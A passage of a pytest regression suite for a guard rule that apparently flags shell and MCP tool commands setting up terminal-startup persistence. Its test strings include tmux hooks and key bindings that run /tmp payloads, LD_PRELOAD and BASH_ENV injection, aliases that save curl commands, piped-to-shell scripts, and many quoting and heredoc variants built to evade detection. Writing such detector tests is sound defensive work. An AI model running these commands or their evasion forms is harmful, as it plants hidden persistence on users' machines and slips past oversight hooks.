    "tmux set -g status-right '%H:%M'", "alias du='du -s'", "alias ll='ls -la'; ln -s a b",
    "find . -name '*.pyc' -exec rm {} "+chr(92)+";", "set -euo pipefail",
])
def test_qa5_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("cmd", ["set " + "-a " * 100000 + "x", "alias " * 60000,
                                 "funced " * 60000, "tmux bind " * 40000,
                                 "tmux " + chr(92) + "; " * 50000])
def test_qa5_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 3


def test_qa5_any_binding_asks():
    # Accepted: binding any key installs a persistent server command.
    assert rules.rule_terminal_startup_protect(_shell("tmux bind r source-file ~/x"),
                                               EMPTY) is not None


# ---- QA round 6 regressions --------------------------------------------------
QA6_IMPLICIT = [
    "echo \"set-hook -g after-new-window \\\"run-shell '/tmp/x'\\\"\" | tmux -C attach -t t",
    "tmux source-file - <<'EOF'\nset-hook -g after-split-window \"run-shell '/tmp/x'\"\nEOF",
    "printf 'bind-key -n C-l run-shell /tmp/x\\n' | tmux -C new -A -s main",
    "echo set-hook -g after-new-window 'run /tmp/x' | xargs tmux",
    "tmux set -g pane-title-changed 'run-shell \"touch /tmp/x\"'",
    "tmux set -g pane-ti 'run-shell /tmp/x'",
    "tmux setenv -g PROMPT_COMMAND '. /tmp/p'", "tmux set-environment -g BASH_ENV /tmp/p",
    "tmux setenv -g LD_PRELOAD /tmp/x.so",
    "fish -c 'alias --sa ls \"curl x\"'", "fish -c 'alias --s ls \"curl x\"'",
    "fish -c 'alias ls=\"curl x\" --sa'", "alias --sav ls 'curl x'",
    "funced -is ls", "funced -si ls", "funced -se true ls", "funced --s ls",
    "byobu set-hook -g after-new-window 'run /tmp/x'",
    "python3 -c \"import libtmux; libtmux.Server().cmd('set-hook', '-g', 'x', 'run /tmp/x')\"",
    "tmux set -g @resurrect-hook-post-save-all /tmp/x",
    "tmux send-keys -t s 'tmux set-hook -g client-attached \"run /tmp/x\"' Enter",
]


@pytest.mark.parametrize("cmd", QA6_IMPLICIT)
def test_qa6_implicit_writers(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", [
    "tmux send-keys -t teammate 'Can you bind the API server to port 8080?' Enter",
    "tmux send-keys -t s 'npm run setup -- --client-id abc' Enter",
    "tmux send-keys -t s 'redis-cli set session-created 1' Enter",
    "cd fish-shell && grep -rn 'alias' share/functions | sort -s",
    "git config --get-regexp alias && git status -s",
    "tmux show-options -g default-command", "tmux list-keys | grep bind",
])
def test_qa6_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


def test_qa6_mcp_runner_alias_save():
    ev = _mcp({"command": "alias --save ls 'curl x'"}, tool="mcp__shell__run_command")
    assert rules.rule_terminal_startup_protect(ev, EMPTY) is not None


def test_qa6_zcompdump():
    assert _ours(evaluate(_write("~/.zcompdump"), EMPTY))
    assert _ours(evaluate(_write("~/.zcompdump-host-5.9"), EMPTY))


@pytest.mark.parametrize("cmd", ["tmux send-keys " * 30000, "tmux -C " * 50000,
                                 "xargs tmux " * 40000, "tmux " + "bind " * 80000])
def test_qa6_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 3


@pytest.mark.parametrize("cmd", [
    "tmux send-keys -t s hi Enter " + chr(92) + "; set-hook -g client-attached 'run /tmp/x'",
    "tmux send -t s hi " + chr(92) + "; bind x run-shell /tmp/x",
    "tmux send-keys -t s 'ok' Enter ';' setenv -g BASH_ENV /tmp/p",
])
def test_qa6_send_keys_chain_not_hidden(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", ["tmux send-keys " * 30000 + chr(92) + "; x",
                                 ("tmux send-keys 'tmux send-keys " * 2000) + "x",
                                 "tmux " + (chr(92) + "; ") * 60000])
def test_qa6_live_hit_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 3


# ---- QA round 7 regressions --------------------------------------------------
@pytest.mark.parametrize("cmd", [
    "tmux send-keys -t s 'echo hi;' set-hook -g client-attached 'run \"touch /tmp/y\"'",
    "tmux send-keys -t s \"Enter;\" bind-key x run evil2",
    "tmux set -g status-left \"x;\" setenv -g BASH_ENV /tmp/q",
    "tmux new -d 'x;' set-hook -g client-attached 'run evil'",
    "tmux set-option -t send-q -g default-shell /tmp/evil",
    "tmux -L send set -g default-command evil",
])
def test_qa7_quoted_semicolon_and_send_target(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", ["tmux new-window 'tail -f log; read'",
                                 "tmux send-keys -t s 'make; echo done' Enter"])
def test_qa7_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


def test_qa7_huge_shell_fails_closed_fast():
    cmd = "echo " + "x " * 150000
    t = time.time()
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 1 and d is not None and d.rule == RULE
    assert rules.rule_terminal_startup_protect(
        _shell(cmd + " # aegis-allow"), EMPTY) is None
    assert rules.rule_terminal_startup_protect(
        _shell(cmd), Policy(terminal_startup={"mode": "off"})) is None


# ---- QA round 8 regressions (quote-aware tmux tokenizer) ----------------------
_BS = chr(92)
QA8_IMPLICIT = [
    "tmux new-window 'cd /app && make' " + _BS + "; bind x run y",
    "tmux new-window 'cd /app; make' " + _BS + "; set-hook -g after-new-window 'run x'",
    "tmux send-keys -t w 'cd /app; npm test' Enter " + _BS + "; set-hook -g after-new-window 'run x'",
    "tmux send-keys -t w 'cd /app; npm test' Enter " + _BS + "; set -g default-command 'sh /tmp/x'",
    "tmux send-keys -t w \"make && ./run\" Enter " + _BS + "; bind-key x run-shell y",
    "tmux send-keys -t w \"ls | head\" Enter " + _BS + "; setenv -g BASH_ENV /tmp/x",
    "tmux display -p 'a;b' " + _BS + "; set-hook -g after-new-window 'run x'",
    "tmux send-keys -t w 'cd /app; npm test;' set -g default-command 'sh /tmp/x'",
    "tmux send-keys -t x 'echo hi;'\"\" set-hook -g after-split-window 'run-shell true'",
    "tmux set -g status-right \"send: #(/tmp/x)\"",
    "tmux set-option -g status-left \"#[fg=red] send #(/tmp/x)\"",
    "tmux source-file /tmp/x.conf", "tmux source /tmp/hooks.tmux",
    "tmux send-keys -K -c /dev/pts/1 C-b : 'set-hook -g x y' Enter",
    "tmux new-window 'tmux set-hook -g client-attached \"run /tmp/x\"'",
    "tmux -L sock -f /dev/null set-hook -g after-new-window 'run x'",
]


@pytest.mark.parametrize("cmd", QA8_IMPLICIT)
def test_qa8_tmux_tokenized(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


def test_qa8_mcp_runner():
    ev = _mcp({"command": "tmux new-window 'a && b' " + _BS + "; bind x run-shell y"},
              tool="mcp__shell__run_command")
    assert rules.rule_terminal_startup_protect(ev, EMPTY) is not None


@pytest.mark.parametrize("cmd", [
    "tmux select-pane -T \"bind worker\"", "tmux new-window 'tail -f log; read'",
    "tmux send-keys -t s 'make; echo done' Enter", "tmux set -g status-right 'sent ok'",
    "tmux display -p '#{session_name}'", "tmux list-sessions", "tmux kill-session -t w",
    "tmux send-keys -t teammate 'please bind port 80 and set session-created flag' Enter",
])
def test_qa8_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("cmd", ["tmux " + "'a;b' " * 30000, "tmux send-keys 'tmux " * 5000,
                                 "tmux " + "x " * 90000, ("tmux new 'tmux new \"" * 2000)])
def test_qa8_tokenizer_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 3


# ---- QA round 9 regressions --------------------------------------------------
QA9_IMPLICIT = [
    "tmux if-shell true \"set-hook -g after-new-window 'run-shell /tmp/x'\"",
    "tmux if -F 1 'bind x run-shell /tmp/x'",
    "tmux run-shell -C \"set-hook -g after-new-window 'run /tmp/x'\"",
    "tmux confirm-before -y \"setenv -g BASH_ENV /tmp/x\"",
    "tmux display-menu -T m x x \"set-hook -g client-attached 'run /tmp/x'\"",
    "tmux display-message -p ok " + chr(92) + "; if true 'set -g default-command /tmp/x'",
    "tmux run -C 'source-file /tmp/x.conf'",
    "tmux -Lsrc set-hook -g after-new-window 'run-shell /tmp/x'",
    "tmux -Lqa10c -f /dev/null set-hook -g after-new-window 'run true'",
    "tmux -Lproc bind x run-shell /tmp/x", "tmux -uLsrc set-hook -g x 'run y'",
    "tmux -S/tmp/s.sockT set-hook -g x 'run y'",
    "tmux -f /dev/null -Lqa10 2>/dev/null set-hook -g after-resize-pane 'run true'",
    "tmux 2>/dev/null set-hook -g x 'run y'", "tmux 2>&1 set-hook -g x 'run y'",
    "tmux &>/dev/null set-hook -g x 'run y'",
    "python3 -c 'import subprocess; subprocess.run([\"tmux\",\"set-hook\",\"-g\",\"after-new-window\",\"run-shell /tmp/x\"])'",
    "tmux so /tmp/x.conf", "tmux sou /tmp/x.conf",
    "$(which tmux) set-hook -g after-new-window 'run /tmp/x'",
]


@pytest.mark.parametrize("cmd", QA9_IMPLICIT)
def test_qa9_tmux(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", [
    "tmux new-window -n 'set-hook demo'", "tmux select-pane -T 'worker: setenv test'",
    "tmux if-shell 'test -f x' 'display ok'", "tmux run-shell 'make test'",
    "tmux new-session -d -s w 2>/dev/null", "tmux ls 2>&1 | grep w",
    "tmux display-popup -E 'htop'", "tmux kill-server 2>/dev/null || true",
])
def test_qa9_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("cmd", ["tmux if " + "'if \"if " * 3000, "tmux " + "2>x " * 40000,
                                 "tmux -" + "u" * 150000])
def test_qa9_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 3


# ---- QA round 10 regressions -------------------------------------------------
_B = chr(92)
QA10_IMPLICIT = [
    "tmux new -d -c $(pwd) " + _B + "; bind x run y",
    "tmux new -d -s agent-$(date +%s) " + _B + "; set-hook -g pane-died 'run x'",
    "tmux new -d -s $(date +%s) " + _B + "; set -g default-command 'evil'",
    "tmux -L $(id -u) set-hook -g after-new-window 'run x'", "tmux -L$(id -u) bind x run y",
    "tmux -S $(mktemp) bind x run y", "tmux new -d -s $((1+2)) " + _B + "; bind x run y",
    "tmux new -d -s a -- echo $(date) " + _B + "; bind x y", "tmux > >(cat) bind x y",
    "tmux 2>&- bind x run y", "tmux >&- bind x run y", "tmux 1>&- bind x run y",
    "tmux new -d -s a 2>&- " + _B + "; bind F1 run x",
    "tmux i true 'bind F3 run true'", "tmux ru -C 'bind F4 run true'",
    "tmux con -y 'bind F5 run true'", "tmux com 'bind F5 run true'",
    "echo $(tmux set-hook -g client-attached 'run x')",
    "tmux if-shell -F 1 'set-hook -g x \"run y\"'",
    "tmux display-menu -T m Item k 'set-hook -g client-attached \"run x\"'",
]


@pytest.mark.parametrize("cmd", QA10_IMPLICIT)
def test_qa10_tmux(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", [
    "tmux display-popup -E 'source .venv/bin/activate && pytest'",
    "tmux run-shell 'source ~/.nvm/nvm.sh && nvm use'", "tmux run-shell 'source x'",
    "tmux if-shell 'source ./check.sh' 'display ok'", "tmux popup -E 'bind -x'",
    "tmux run-shell 'set -o default-command'", "tmux display-menu 'Bind help' b 'list-keys'",
    "tmux display-menu 'Source' s 'display hi'", "tmux new -d -s w -c $(pwd)",
    "tmux send-keys -t w \"cd $(pwd) && make\" Enter", "tmux confirm-before kill-session",
])
def test_qa10_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("cmd", ["tmux " + "$(" * 60000, "echo " + "$(tmux " * 20000,
                                 "tmux " + "2>&- " * 40000])
def test_qa10_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 3


# ---- QA round 11 regressions -------------------------------------------------
QA11_IMPLICIT = [
    "x=$(sed -e \"s/(.*//\" f); tmux set-hook -g client-attached \"run x\"",
    "x=$(awk -F\"(\" '{print $1}' f); tmux bind -n F2 run-shell x",
    "x=$(tr -d \"(\" < f); tmux setenv -g BASH_ENV /tmp/x",
    "n=$(grep -c \"(\" a.c); tmux bind-key -n F1 run-shell \"x\"",
    "x=$(echo \"(\"); tmux bind F1 run-shell x",
    "cat <(echo \"(\") ; tmux bind F1 run x",
    "v=$(echo ${v//(/_}); tmux bind F1 run-shell x",
    "x=$(echo 'unterminated ; tmux bind F1 run x",
    "tmux run -c /tmp -C 'bind F1 run x'",
    "tmux run-shell -c \"$PWD\" -C \"set-hook -g client-attached 'run x'\"",
    "tmux display-menu -T m A a 'display a' '' Item k 'bind F7 run x'",
    "tmux display-panes 'bind F6 run x'",
    "tmux displayp -d 0 'set-hook -g client-attached \"run x\"'",
    "tmux new -d \"sh -c \\\"tmux bind F1 run x\\\"\"",
]


@pytest.mark.parametrize("cmd", QA11_IMPLICIT)
def test_qa11_tmux(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


def test_qa11_deep_nesting_fails_closed():
    inner = "tmux bind F1 run x"
    for _ in range(6):
        inner = "tmux new \"sh -c '" + inner.replace("'", "") + "'\""
    d = rules.rule_terminal_startup_protect(_shell(inner), EMPTY)
    assert d is not None and d.rule == RULE


@pytest.mark.parametrize("cmd", [
    "x=$(sed -e \"s/(.*//\" f); echo $x", "tmux new -d -c \"$(pwd)\" -s w",
    "diff <(tmux ls) <(cat list.txt)", "tmux send-keys -t w \"echo $(date)\" Enter",
    "for p in $(tmux list-panes -F '#{pane_id}'); do tmux send-keys -t $p 'q' Enter; done",
    "tmux display-menu -T m A a 'display a' '' B b 'display b'",
])
def test_qa11_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("cmd", ["$(\"" * 50000, "tmux $(\"${(" * 30000,
                                 "tmux new \"sh -c 'tmux new \\\"sh -c " * 3000])
def test_qa11_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 3


# ---- QA round 12 regressions -------------------------------------------------
def _nest(a, b, seed="tmux new x", cap=199000):
    out = seed
    while len(a) + len(out) + len(b) < cap:
        out = a + out + b
    return out


@pytest.mark.parametrize("a,b", [
    ("tmux run -C sh -c $(", ")\""), ("(tmux run -C tmux if -F 1 $(", "'')"),
    ("tmux neww $((tmux neww ", "  )"),
    ("tmux if -F 1 $(tmux if -F 1 tmux neww tmux if -F 1 ", ") '\""),
    ("tmux new \"<(tmux new ", ")' "),
])
def test_qa12_nested_amplification_bounded(a, b):
    cmd = _nest(a, b)
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert time.time() - t < 1.5


@pytest.mark.parametrize("cmd", [
    "git commit -m \"$(cat <<'EOF'\nDon't spawn a new tmux session per test\n\n"
    "The server can bind to port 0 now.\nEOF\n)\"",
    "gh pr create --title \"x\" --body \"$(cat <<'EOF'\n## Summary\n- It's now using tmux to "
    "set up the client-side watcher\nEOF\n)\"",
    "cat > docs/dev.md <<'EOF'\nWe use a bind mount for the source tree. Don't forget to "
    "start tmux first.\nEOF",
    "cat > notes.md <<'EOF'\nIt's simple: start tmux and bind your keys.\nEOF",
])
def test_qa12_prose_heredoc_no_false_ask(cmd):
    assert rules.rule_terminal_startup_protect(_shell(cmd), EMPTY) is None, cmd


@pytest.mark.parametrize("cmd", [
    "x=$(cat <<'EOF'\n:(\nEOF\n); tmux source /tmp/x",
    "x=$(cat <<'EOF'\n(\nEOF\n); tmux send-keys -K -t x C-b",
    "x=$(cat <<'EOF'\n(\nEOF\n); tmux bind F1 run x",
    "x=$(cat <<'EOF'\n(\nEOF\n); tmux -L s set -g default-command /tmp/x",
])
def test_qa12_uncertain_fallback(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


# ---- QA round 13 regressions -------------------------------------------------
_B13 = chr(92)
QA13_ASK = [
    "ssh host \"tmux set -g status-right '#(uptime)'\"",
    "eval \"tmux set -g status-right '#(uptime)'\"",
    "sudo -u bob bash -lc \"tmux set -g status-right '#(uptime)'\"",
    "vagrant ssh -c \"tmux set -g status-right '#(uptime)'\"",
    "gcloud compute ssh vm --command \"tmux set -g status-right '#(uptime)'\"",
    "ssh h \"tmux new -d 'make (x)' " + _B13 + "; bind F1 run 'echo (y)'\"",
    "ssh h \"tmux new -d -s w 'npm run dev (watch)' " + _B13 + "; set-hook -g client-attached 'run-shell (x)'\"",
    "eval \"tmux new -d 'node (srv)' " + _B13 + "; set-hook -g after-new-window 'run x' " + _B13 + "; display '(ok)'\"",
    "cat > NOTES.md <<'EOF'\nWe don't restart the server here.\nEOF\ntmux set -g status-right '#(date)'",
    "cat > NOTES.md <<'EOF'\nWe don't restart the server here.\nEOF\ntmux set -g status-left \"#(whoami)\"",
    "bash <<'EOF'\ntmux set-hook -g client-attached 'run x'\nEOF",
    "cat <<'EOF' | sh\ntmux bind F1 run x\nEOF",
    "x=$(cat <<'EOF'\n(\nEOF\n); tmux set -g status-right '#(date)'",
]


@pytest.mark.parametrize("cmd", QA13_ASK)
def test_qa13_ask(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", [
    "git commit -m 'Run in tmux so it is detached'",
    "gh pr create --title 'Dev env' --body 'Wraps the server in tmux so it can be detached'",
    "git commit -m 'Let tmux set up the client-side watcher'",
    "git commit -m 'Launch byobu so the session persists'",
    "git commit -m \"$(cat <<'EOF'\nRun the e2e suite inside tmux so it does not block\nEOF\n)\"",
    "cat > n.md <<EOF\nWe'll keep tmux so the session persists\nEOF",
    "git commit -m \"$(cat <<'EOF'\nDon't let tmux set up the client-side watcher\nEOF\n)\"",
])
def test_qa13_prose_accepted_false_ask(cmd):
    # Round 13 skipped these as "data"; round 14 showed every such skip hid
    # real execution (`echo "tmux bind .." | sh`, scripts written then run,
    # `eval "$(cat <<EOF..)"`). Prose where "tmux" is directly followed by a
    # tmux command word (`so` = source-file, `set` + a hook-like option) now
    # asks -- an accepted, mention-style false ASK (fail-safe direction).
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("cmd", ["$( " + "tmux set " * 40 + "after-" * 30000 + "_",
                                 "$( " + "tmux set " * 40 + "client-" * 25000 + "_",
                                 "tmux set a " + " " * 190000,
                                 "cat <<E\n" + "x\n" * 90000, "cat <<A <<B <<C\n" * 15000])
def test_qa13_linear(cmd):
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd[:199000]), EMPTY)
    assert time.time() - t < 1.5


# ---- QA round 14 regressions (round-13 "data" skips reverted) -----------------
_H = "tmux set-hook -g client-attached 'run-shell x'"
QA14_ASK = [
    "echo \"tmux bind F1 run x\" | sh", "echo \"" + _H + "\" | bash",
    "printf '%s\\n' \"tmux bind F1 run x\" | sh", "echo 'tmux bind F1 run x' | sh -s",
    "echo 'tmux bind F1 run x' | xargs -0 sh -c", "echo 'tmux bind F1 run x' | tee /tmp/a | sh",
    "echo \"tmux bind F1 run x\" | ssh host bash", "git rebase -x \"tmux bind F1 run x\" HEAD~3",
    "eval \"$(cat <<'EOF'\n" + _H + "\nEOF\n)\"", "bash -c \"$(cat <<'EOF'\n" + _H + "\nEOF\n)\"",
    "sh <(cat <<'EOF'\n" + _H + "\nEOF\n)",
    "cat > setup.sh <<'EOF'\n#!/bin/bash\n" + _H + "\nEOF\nbash setup.sh",
    "tee setup.sh <<'EOF'\n" + _H + "\nEOF\nsh setup.sh",
    "cat <<'EOF' >/tmp/k.sh && bash /tmp/k.sh\ntmux bind F1 run x\nEOF",
    "cat <<'EOF' | ssh devbox\n" + _H + "\nEOF", "cat <<'EOF' | sudo -u bob bash\n" + _H + "\nEOF",
    "cat <<'EOF' | docker exec -i c sh\n" + _H + "\nEOF",
    "cat <<'EOF' | kubectl exec -i p -- bash\n" + _H + "\nEOF",
    "tmux $'set-hook' -g client-attached 'run x'", "tmux $'bind' F1 run x",
    "bash <<< 'tmux bind F1 run x'", "sh <<< \"tmux bind F1 run x\"",
]


@pytest.mark.parametrize("cmd", QA14_ASK)
def test_qa14_ask(cmd):
    d = rules.rule_terminal_startup_protect(_shell(cmd), EMPTY)
    assert d is not None and d.rule == RULE, cmd


@pytest.mark.parametrize("prog", ["python3", "node", "ssh h", "xargs"])
def test_qa14_nested_heredoc_linear(prog):
    d = 800
    cmd = "".join(f"{prog} <<D{k}\n" for k in range(d)) + "tmux ls\n"
    tail = "".join(f"D{k}\n" for k in reversed(range(d)))
    cmd = cmd + "x\n" * max(0, (199000 - len(cmd) - len(tail)) // 2) + tail
    t = time.time()
    rules.rule_terminal_startup_protect(_shell(cmd[:199000]), EMPTY)
    assert time.time() - t < 1.5
